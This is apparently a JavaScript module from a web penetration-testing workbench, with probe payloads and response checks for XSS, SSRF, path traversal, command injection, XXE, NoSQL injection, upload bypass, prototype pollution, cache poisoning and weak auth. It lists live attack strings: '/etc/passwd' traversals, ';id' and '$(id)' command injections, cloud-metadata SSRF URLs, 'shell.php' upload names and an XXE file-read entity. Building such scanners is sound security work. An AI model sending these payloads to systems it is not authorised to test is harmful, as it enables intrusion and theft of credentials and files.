  if (at < 0) return { reflected: false, context: "none", dangerous: false, broke: [] };
  const broke = [];
  if (text.includes(`<${marker}>`)) broke.push("tag"); // raw < and > survived → HTML injection
  const after = text.slice(at + marker.length, at + marker.length + 2);
  if (after.startsWith('"')) broke.push("double-quote");
  if (after.startsWith("'")) broke.push("single-quote");
  const context = xssContextAt(text, at);
  const dangerous =
    broke.includes("tag") ||
    (context === "attr-double" && broke.includes("double-quote")) ||
    (context === "attr-single" && broke.includes("single-quote")) ||
    (context === "js" && (broke.includes("single-quote") || broke.includes("double-quote")));
  return { reflected: true, context, dangerous, broke };
}

// A client-side value an attacker controls (source) and a place that turns a string into live
// markup or code (sink). A script that has both, with nothing between them, is a DOM-XSS candidate.
const DOM_SOURCE = /location\s*\.\s*(?:hash|search|href|pathname)|document\s*\.\s*(?:URL|documentURI|referrer|location)|window\s*\.\s*name/;
const DOM_SINK = /\.\s*(?:innerHTML|outerHTML)\s*=|\.\s*insertAdjacentHTML\s*\(|document\s*\.\s*write(?:ln)?\s*\(|\beval\s*\(|new\s+Function\s*\(/;

/** DOM-XSS tells: inline <script> blocks that read an attacker-controlled source AND write to a
 *  markup/code sink. A static read of the page's own script — it runs nothing. */
export function domXssSinks(body) {
  const out = [];
  for (const m of String(body || "").matchAll(/<script\b[^>]*>([\s\S]*?)<\/script>/gi)) {
    const code = m[1] || "";
    const src = code.match(DOM_SOURCE);
    const sink = code.match(DOM_SINK);
    if (src && sink) out.push({ source: src[0].replace(/\s+/g, ""), sink: sink[0].replace(/\s+/g, ""), snippet: code.trim().slice(0, 160) });
  }
  return out;
}

/** One XSS verdict from whichever checks were run (each optional). */
export function xssVerdict({ reflected, stored, dom } = {}) {
  const signals = [];
  if (reflected && reflected.dangerous) signals.push(`reflected (${reflected.context} context; ${reflected.broke.join("+")} survived unescaped)`);
  if (stored && stored.dangerous) signals.push(`stored (the marker is rendered unescaped by the view endpoint; ${stored.broke.join("+")})`);
  if (dom && dom.length) signals.push(`DOM tell (${dom.length} source→sink: ${dom.map((d) => `${d.source}→${d.sink}`).join(", ")})`);
  return { vulnerable: signals.length > 0, signals, label: signals.length ? `XSS — ${signals.join("; ")}` : "no XSS tell this run" };
}

// ---- Open redirect, CORS, CSRF (owner, Dec 30 2026) --------------------------
// Three light checks on a request and its response headers. Open-redirect sends one probe through a
// parameter; CORS re-sends once with a foreign Origin; CSRF is a static read of the request. All go
// through the scope-gated pentest-send. Header lookups are case-insensitive.

/** The value of a response header by name (first match), case-insensitive. */
export function headerValue(headers, name) {
  const n = String(name).toLowerCase();
  return (headers || []).find((h) => String(h.name).toLowerCase() === n)?.value || "";
}

// A canary host to drop into a redirect parameter: unlikely to be a real destination, so if it comes
// back in Location the parameter is an open redirect. Not a real site (nothing is ever fetched from it).
export const REDIRECT_CANARY = "gxr3dir.example";

/** Open redirect: the probe response is a 3xx whose Location points at the canary host we injected. */
export function openRedirectFinding(res, canaryHost = REDIRECT_CANARY) {
  const status = res?.status ?? 0;
  const location = headerValue(res?.headers, "location");
  const redirects = status >= 300 && status < 400;
  // Canary as the host, not merely somewhere in a query string (…?next=//canary is still a break-out,
  // but a bare substring like …&ref=canary is not). Accept scheme-relative and absolute forms.
  let host = "";
  try { host = new URL(location, "http://base.invalid/").host; } catch { host = ""; }
  const dangerous = redirects && (host === canaryHost || location.includes(`//${canaryHost}`));
  return { redirects, location, dangerous };
}

/** CORS: the response reflects the foreign Origin we sent AND allows credentials — an arbitrary site
 *  could then read authenticated responses. A bare `*` is informational (browsers block it + creds). */
export function corsFinding(resHeaders, sentOrigin) {
  const acao = headerValue(resHeaders, "access-control-allow-origin");
  const acac = headerValue(resHeaders, "access-control-allow-credentials").toLowerCase() === "true";
  const reflectsOrigin = !!sentOrigin && acao === sentOrigin;
  const wildcard = acao === "*";
  return { acao, acac, reflectsOrigin, wildcard, dangerous: reflectsOrigin && acac };
}

// A field name that carries an anti-CSRF token, in a header, query or body.
const CSRF_FIELD = /csrf|xsrf|_token\b|authenticity_token|antiforgery|requestverificationtoken/i;

/** CSRF: a state-changing, cookie-authenticated request with no anti-CSRF token. If the Set-Cookie
 *  that established the session is available, a missing SameSite=Lax/Strict confirms exposure; if it
 *  is not available, the missing token alone is still flagged (SameSite unknown). */
export function csrfFinding(request, setCookies = []) {
  const method = String(request?.method || "GET").toUpperCase();
  const stateChanging = ["POST", "PUT", "PATCH", "DELETE"].includes(method);
  const headers = request?.headers || [];
  const hasCookie = headers.some((h) => String(h.name).toLowerCase() === "cookie" && h.value);
  let hasToken = headers.some((h) => CSRF_FIELD.test(h.name));
  try { for (const [k] of new URL(request.url).searchParams) if (CSRF_FIELD.test(k)) hasToken = true; } catch { /* bad url, no query */ }
  for (const [k] of new URLSearchParams(request?.body || "")) if (CSRF_FIELD.test(k)) hasToken = true;
  // null = unknown (no Set-Cookie seen); true = a session cookie lacks SameSite=Lax/Strict.
  const sameSiteMissing = setCookies.length
    ? setCookies.some((c) => /session|sid|auth|token/i.test(c) && !/samesite\s*=\s*(lax|strict)/i.test(c))
    : null;
  const dangerous = stateChanging && hasCookie && !hasToken && sameSiteMissing !== false;
  return { stateChanging, hasCookie, hasToken, sameSiteMissing, dangerous };
}

// ---- Server-side injection probes: path traversal, command, SSTI, SSRF -------
// Each injects a payload into one parameter and reads the response for a tell that the payload was
// INTERPRETED, not merely echoed. The tells are real-world (a passwd line, `id` output, an evaluated
// expression, cloud metadata); a lab-flag marker is also honoured so a practice lab confirms cleanly.
// More aggressive than the quick fuzz — scope-gated, opt-in, and arm-to-confirm in the UI.

export const PATH_TRAVERSAL_PAYLOADS = [
  "../../../../../../etc/passwd",
  "....//....//....//....//etc/passwd",
  "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
  "../../../../../../windows/win.ini",
];
/** Path traversal: the response carries the contents of a file outside the intended directory. */
export function pathTraversalFinding(body) {
  const text = String(body || "");
  const passwd = /root:.*:0:0:/.test(text);
  const winIni = /\[fonts\]|\[extensions\]|for 16-bit app support/i.test(text);
  const flag = /lab-flag\{[^}]*path/i.test(text);
  return { hit: passwd || winIni || flag, evidence: passwd ? "/etc/passwd contents (root:…:0:0:)" : winIni ? "win.ini contents" : flag ? "lab flag" : "", dangerous: passwd || winIni || flag };
}

export const CMD_PAYLOADS = [";id", "|id", "`id`", "$(id)", "& whoami", "%0aid"];
/** Command injection: the response carries OS command output (the `id` program's uid/gid line). */
export function cmdInjectionFinding(body) {
  const text = String(body || "");
  const idOut = /uid=\d+\([^)]*\)\s+gid=\d+/.test(text);
  const flag = /lab-flag\{[^}]*(cmd|rce|exec)/i.test(text);
  return { hit: idOut || flag, evidence: idOut ? "id output (uid=…(…) gid=…)" : flag ? "lab flag" : "", dangerous: idOut || flag };
}

// A product no ordinary page would contain (1234 × 5678 = 7006652), so seeing it means the template
// engine evaluated our expression. Several engine syntaxes are offered.
export const SSTI_PAYLOADS = [
  { v: "{{1234*5678}}", want: "7006652" },
  { v: "${1234*5678}", want: "7006652" },
  { v: "#{1234*5678}", want: "7006652" },
  { v: "{%print(1234*5678)%}", want: "7006652" },
];
/** SSTI: the engine evaluated our expression — the product appears and the raw expression does not. */
export function sstiFinding(body, payload, want) {
  const text = String(body || "");
  const evaluated = text.includes(want) && !text.includes(payload);
  const flag = /lab-flag\{[^}]*(ssti|template)/i.test(text);
  return { hit: evaluated || flag, evaluated, dangerous: evaluated || flag };
}

export const SSRF_PAYLOADS = [
  "http://169.254.169.254/latest/meta-data/",
  "http://metadata.google.internal/computeMetadata/v1/",
  "http://localhost/admin",
  "http://127.0.0.1/",
  "http://[::1]/",
];
/** SSRF: the server fetched an internal/metadata address for us — the response carries a tell only an
 *  internal fetch would return (cloud metadata fields, or the lab's internal marker). */
export function ssrfFinding(body) {
  const text = String(body || "");
  const meta = /ami-id|instance-id|iam\/security-credentials|computeMetadata|<title>\s*metadata/i.test(text);
  const flag = /lab-flag\{[^}]*ssrf/i.test(text);
  return { hit: meta || flag, evidence: meta ? "cloud-metadata contents" : flag ? "lab flag" : "", dangerous: meta || flag };
}

/** One server-side-injection verdict from whichever probes landed (each optional). */
export function injectionVerdict({ path, cmd, ssti, ssrf } = {}) {
  const signals = [];
  if (path && path.dangerous) signals.push(`path traversal (${path.evidence})`);
  if (cmd && cmd.dangerous) signals.push(`command injection (${cmd.evidence})`);
  if (ssti && ssti.dangerous) signals.push("SSTI (the server evaluated the expression)");
  if (ssrf && ssrf.dangerous) signals.push(`SSRF (${ssrf.evidence})`);
  return { vulnerable: signals.length > 0, signals, label: signals.length ? `Server-side injection — ${signals.join("; ")}` : "no server-side injection tell this run" };
}

// ---- File-upload type matrix (owner, Dec 30 2026) ---------------------------
// Re-sends a captured multipart upload with a dangerous filename/extension (and content-type), to
// see which an app accepts. "Accepted" is strong when the app says so (a lab marker, or an echoed
// stored path); otherwise a 2xx with no visible rejection is a weaker "possibly accepted — verify".

// extension × declared type, worst-first. `type: null` keeps the original part's Content-Type.
export const UPLOAD_PAYLOADS = [
  { name: "shell.php", type: "image/jpeg", note: "PHP body, image type" },
  { name: "shell.jpg.php", type: "image/jpeg", note: "double extension" },
  { name: "shell.php.jpg", type: "application/x-php", note: "trailing image ext" },
  { name: "shell.pHp", type: "image/jpeg", note: "case-varied extension" },
  { name: "shell.phtml", type: "image/jpeg", note: "phtml" },
  { name: "shell.svg", type: "image/svg+xml", note: "SVG (stored XSS)" },
  { name: "shell.jsp", type: "image/jpeg", note: "JSP" },
  { name: "shell.aspx", type: "image/jpeg", note: "ASPX" },
];

/** True if a request body looks like a multipart form file upload (has a part with filename="…"). */
export function isFileUpload(request) {
  const ctype = (request?.headers || []).find((h) => /^content-type$/i.test(h.name))?.value || "";
  return /multipart\/form-data/i.test(ctype) && /filename="/.test(request?.body || "");
}

/** A copy of a multipart body with the first file part's filename (and, if given, its Content-Type)
 *  changed. Leaves the boundaries and every other part exactly as they were. */
export function setUploadName(body, name, type) {
  let out = String(body || "").replace(/filename="[^"]*"/, `filename="${name}"`);
  if (type) out = out.replace(/(filename="[^"]*"\r?\n[^\S\r\n]*Content-Type:[^\S\r\n]*)[^\r\n]+/i, `$1${type}`);
  return out;
}

/** What an upload response says: strong = the app marked the dangerous type accepted (lab marker or
 *  an explicit accept); weak = a 2xx with no visible rejection message. */
export function uploadFinding(res) {
  const status = res?.status ?? 0;
  const body = String(res?.body || "");
  const strong = /lab-flag\{[^}]*upload/i.test(body) || /dangerous_type_accepted"?\s*:\s*true/i.test(body);
  const rejected = /(not allowed|invalid file|rejected|forbidden|unsupported|bad extension|must be an image|only .*(jpe?g|png|gif|image).*(allowed|permitted))/i.test(body);
  const ok2xx = status >= 200 && status < 300;
  const accepted = strong || (ok2xx && !rejected);
  return { status, strong, rejected, accepted, dangerous: accepted };
}

// ---- XXE: XML external-entity injection (owner, Dec 30 2026) ----------------
// Re-sends a captured XML POST as a document that declares an external entity pointing at a local
// file, and flags the response if the file's contents come back (in-band read). A read only; the
// payload asks the parser to resolve a file: URL — standard XXE test, scope-gated like every send.

/** True if the request carries an XML body (by Content-Type, or a body that starts like XML). */
export function isXmlBody(request) {
  const ctype = (request?.headers || []).find((h) => /^content-type$/i.test(h.name))?.value || "";
  if (/\bxml\b/i.test(ctype)) return true;
  return /^\s*<(\?xml|!DOCTYPE|[a-zA-Z])/.test(request?.body || "");
}

// Local files an in-band XXE read reveals; a blind/OOB variant would use an http:// entity + your
// own listener (left to manual Edit & resend, since the workbench runs no callback server).
export const XXE_FILES = ["file:///etc/passwd", "file:///c:/windows/win.ini"];

/** The XXE payload bodies to try: a self-contained document per target file. */
export function xxePayloads() {
  return XXE_FILES.map((f) => ({
    note: f,
    body: `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "${f}">]><r>&xxe;</r>`,
  }));
}

/** What an XXE probe response says: the parser resolved the external entity and returned the file. */
export function xxeFinding(body) {
  const text = String(body || "");
  const passwd = /root:.*:0:0:/.test(text);
  const winIni = /\[fonts\]|\[extensions\]|for 16-bit app support/i.test(text);
  const flag = /lab-flag\{[^}]*xxe/i.test(text);
  return { hit: passwd || winIni || flag, evidence: passwd ? "/etc/passwd contents (root:…:0:0:)" : winIni ? "win.ini contents" : flag ? "lab flag" : "", dangerous: passwd || winIni || flag };
}

// ---- NoSQL injection: query-operator injection (owner, Dec 30 2026) ---------
// Turns a chosen parameter into a Mongo-style operator (pass -> pass[$ne]=…) and checks whether the
// app authenticates or returns data where the same request with a plain junk value does not. The
// baseline is the SAME request with a junk plain value, so a flip from fail to success is the tell.

export const NOSQL_OPS = [
  { op: "$ne", value: "x" },
  { op: "$gt", value: "" },
  { op: "$regex", value: ".*" },
];

/** A copy of `request` with `loc`'s parameter rewritten as a NoSQL operator. For a urlencoded body or
 *  a query it uses the bracket-key form (pass[$ne]=value, brackets left literal so a qs parser nests
 *  them); for a JSON body it sets the field to an operator object ({ "$ne": value }). */
export function nosqlInject(request, loc, op, value) {
  const out = { url: request.url, method: request.method, headers: (request.headers || []).map((h) => ({ ...h })), body: request.body || "" };
  const ctype = (request.headers || []).find((h) => /^content-type$/i.test(h.name))?.value || "";
  if (/json/i.test(ctype) && loc.where === "body") {
    try {
      const obj = JSON.parse(request.body || "{}");
      obj[loc.name] = { [op]: value };
      out.body = JSON.stringify(obj);
      return out;
    } catch { /* not JSON after all — fall through to the bracket form */ }
  }
  const rawKey = `${loc.name}[${op}]`;
  if (loc.where === "query") {
    const u = new URL(request.url);
    const keep = [...u.searchParams.entries()].filter(([k]) => k !== loc.name);
    u.search = "";
    for (const [k, v] of keep) u.searchParams.append(k, v);
    out.url = `${u.toString()}${u.search ? "&" : "?"}${rawKey}=${encodeURIComponent(value)}`;
  } else if (loc.where === "body") {
    const keep = [...new URLSearchParams(request.body || "")].filter(([k]) => k !== loc.name).map(([k, v]) => `${encodeURIComponent(k)}=${encodeURIComponent(v)}`);
    keep.push(`${rawKey}=${encodeURIComponent(value)}`);
    out.body = keep.join("&");
  }
  return out;
}

/** The operator worked: the probe authenticated or returned data where the junk-value baseline did
 *  not. A flip from a failing status (>=400) to success (2xx), an auth/flag tell, is the signal. */
export function nosqlFinding(baseline, res) {
  const bStatus = baseline?.status ?? 0;
  const rStatus = res?.status ?? 0;
  const body = String(res?.body || "");
  const flag = /lab-flag\{[^}]*nosql/i.test(body);
  const authed = /authed_as|"authenticated"\s*:\s*true|"token"|"session_?id"|logged in/i.test(body);
  const statusFlip = bStatus >= 400 && rStatus >= 200 && rStatus < 300;
  const dangerous = flag || statusFlip || (rStatus >= 200 && rStatus < 300 && authed);
  return { hit: dangerous, flag, statusFlip, status: [bStatus, rStatus], dangerous };
}

// ---- GraphQL introspection (owner, Dec 30 2026) -----------------------------
// Sends an introspection query to a GraphQL endpoint and flags a server that answers with its full
// schema — introspection left on in production hands an attacker the whole type/query/mutation map.
// A read only.

export const GRAPHQL_INTROSPECTION = JSON.stringify({ query: "query IntrospectionQuery { __schema { queryType { name } types { name kind } } }" });

/** True if a request looks like GraphQL: a /graphql path, or a JSON body carrying a `query` string. */
export function isGraphqlRequest(request) {
  if (/\/graphql\b/i.test(request?.url || "")) return true;
  try { return typeof JSON.parse(request?.body || "{}").query === "string"; } catch { return false; }
}

/** The endpoint answered the introspection query with a schema (introspection is enabled). */
export function graphqlFinding(res) {
  const body = String(res?.body || "");
  const schema = /"__schema"|"queryType"|"__type"|"types"\s*:\s*\[/.test(body);
  const flag = /lab-flag\{[^}]*graphql/i.test(body);
  return { hit: schema || flag, introspectionEnabled: schema, flag, dangerous: schema || flag };
}

// ---- Prototype pollution (owner, Dec 30 2026) -------------------------------
// Adds a __proto__ key to a JSON body (a merge/update endpoint) and flags a server that merges it —
// a polluted prototype can grant admin, bypass checks, or reach RCE via a gadget. The payload only
// sets a marker property; it changes nothing on this side.

/** A copy of a JSON body with a __proto__ pollution key inserted (other fields kept). The key is
 *  injected by string surgery because `__proto__` in an object literal is the prototype setter, not
 *  an own property. A non-object body is replaced by a standalone pollution payload. */
export function protoInject(body) {
  const text = String(body || "").trim();
  const inject = `"__proto__":{"gxpolluted":true}`;
  if (text.startsWith("{")) {
    const inner = text.slice(1).replace(/^\s+/, "");
    return inner.startsWith("}") ? `{${inject}${inner}` : `{${inject},${inner}`;
  }
  return `{${inject}}`;
}

/** The server merged our __proto__ key (prototype pollution), by an explicit tell or the lab flag. */
export function protoPollutionFinding(res) {
  const body = String(res?.body || "");
  const merged = /dangerous_key_merged"?\s*:\s*true|"polluted"\s*:\s*true|__proto__.*merged/i.test(body);
  const flag = /lab-flag\{[^}]*proto/i.test(body);
  return { hit: merged || flag, merged, flag, dangerous: merged || flag };
}

// ---- Insecure deserialization (owner, Dec 30 2026) --------------------------
// Sends base64 blobs carrying a KNOWN gadget marker (a Java/PHP/Python serialized object header) and
// flags a server that instantiates them. The markers are benign objects (a HashMap, a stdClass, an
// OrderedDict ref) — no gadget chain, no command — so this detects a vulnerable deserializer without
// running anything on the target.
export function deserPayloads() {
  return [
    { note: "Java (rO0AB…)", body: "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==" }, // base64 Java serialized HashMap header
    { note: "PHP object", body: btoa('O:8:"stdClass":0:{}') },
    { note: "Python object", body: btoa("!!python/object:collections.OrderedDict {}") },
  ];
}

/** The server deserialized our blob into an object (insecure deserialization): an explicit tell, a
 *  __wakeup/gadget mention, or the lab flag. */
export function deserFinding(res) {
  const body = String(res?.body || "");
  const instantiated = /object_instantiated"?\s*:\s*true|"deserialized"\s*:\s*true|__wakeup|ObjectInputStream|gadget/i.test(body);
  const flag = /lab-flag\{[^}]*deser/i.test(body);
  return { hit: instantiated || flag, instantiated, flag, dangerous: instantiated || flag };
}

// ---- Web cache poisoning (owner, Dec 30 2026) ------------------------------
// Sends an unkeyed request header (X-Forwarded-Host, …) with a marker host, and flags a response
// that (a) reflects the marker into the body AND (b) is cacheable AND (c) does not key the cache on
// that header (no Vary) — so the poisoned response would be served to other users. A read only.

export const CACHE_MARKER = "gxcache.evil.example";
export const CACHE_UNKEYED_HEADERS = ["X-Forwarded-Host", "X-Forwarded-Scheme", "X-Host", "X-Forwarded-Server", "X-Original-URL"];

/** headerValue, case-insensitive (local copy to avoid import churn). */
function hv(headers, name) {
  const n = name.toLowerCase();
  return (headers || []).find((h) => String(h.name).toLowerCase() === n)?.value || "";
}

/** The response reflects our injected unkeyed header into the body, is cacheable, and is not keyed on
 *  that header — i.e. a poisoned copy would be cached and served to others. */
export function cacheFinding(res, marker, headerName) {
  const body = String(res?.body || "");
  const reflected = body.includes(marker);
  const cc = hv(res?.headers, "cache-control");
  const vary = hv(res?.headers, "vary");
  const cacheable = (/public|max-age=[1-9]|s-maxage=[1-9]/i.test(cc) || (!cc && hv(res?.headers, "expires"))) && !/no-store|private|no-cache/i.test(cc);
  const keyed = new RegExp(headerName.replace(/[-]/g, "\\-"), "i").test(vary);
  const flag = /lab-flag\{[^}]*cache/i.test(body);
  return { reflected, cacheable: !!cacheable, keyed, flag, dangerous: (reflected && !!cacheable && !keyed) || flag };
}

// ---- Auth: missing rate limit + weak reset token (owner, Dec 30 2026) -------
// Two checks on authentication endpoints. Rate limit: resend a login several times and flag the
// absence of any throttle. Reset token: read a password-reset response and flag a guessable token.

export const AUTH_RATE_ATTEMPTS = 8;

/** No throttle: none of the repeated attempts was rate-limited. A throttle is a 429, a Retry-After
 *  header, or an explicit message/true value — NOT the mere presence of the word "rate_limited",
 *  which a response may carry set to false (that would hide a real missing-throttle vuln). */
export function rateLimitFinding(responses) {
  const list = responses || [];
  const retryAfter = (r) => (r?.headers || []).some((h) => /^retry-after$/i.test(h.name));
  const throttled = (r) =>
    (r?.status ?? 0) === 429 ||
    retryAfter(r) ||
    /too many requests|rate[ _-]?limit(?:ed|s)?\s*(?:exceeded|reached|hit)|"rate_limited"\s*:\s*true|"throttled"\s*:\s*true|please slow down/i.test(String(r?.body || ""));
  const limited = list.some(throttled);
  return { limited, attempts: list.length, dangerous: list.length >= 5 && !limited };
}

/** A weak password-reset token: numeric/sequential or shorter than 16 chars (guessable), or the lab
 *  flag. Extracts the first token-like value from the response. */
export function resetTokenFinding(res) {
  const body = String(res?.body || "");
  const flag = /lab-flag\{[^}]*(weak-reset|reset)/i.test(body);
  const m = body.match(/"?(?:reset_?token|token|code|otp)"?\s*[:=]\s*"?([A-Za-z0-9_-]{3,})/i);
  const token = m ? m[1] : "";
  const weak = !!token && (/^\d{1,12}$/.test(token) || token.length < 16);
  return { token, weak, flag, dangerous: weak || flag };
}

/** The empty request list, in words that are true: nothing is "recording" while paused or cut off. */
export function listEmptyText({ held, recording, lost }) {
  if (held) return "No request matches this filter.";
  if (lost) return `Not recording: ${lost}.`;
  return recording ? "Recording. Reload the page, or use it, to see its requests here." : "Paused. Press Paused to record again.";
}
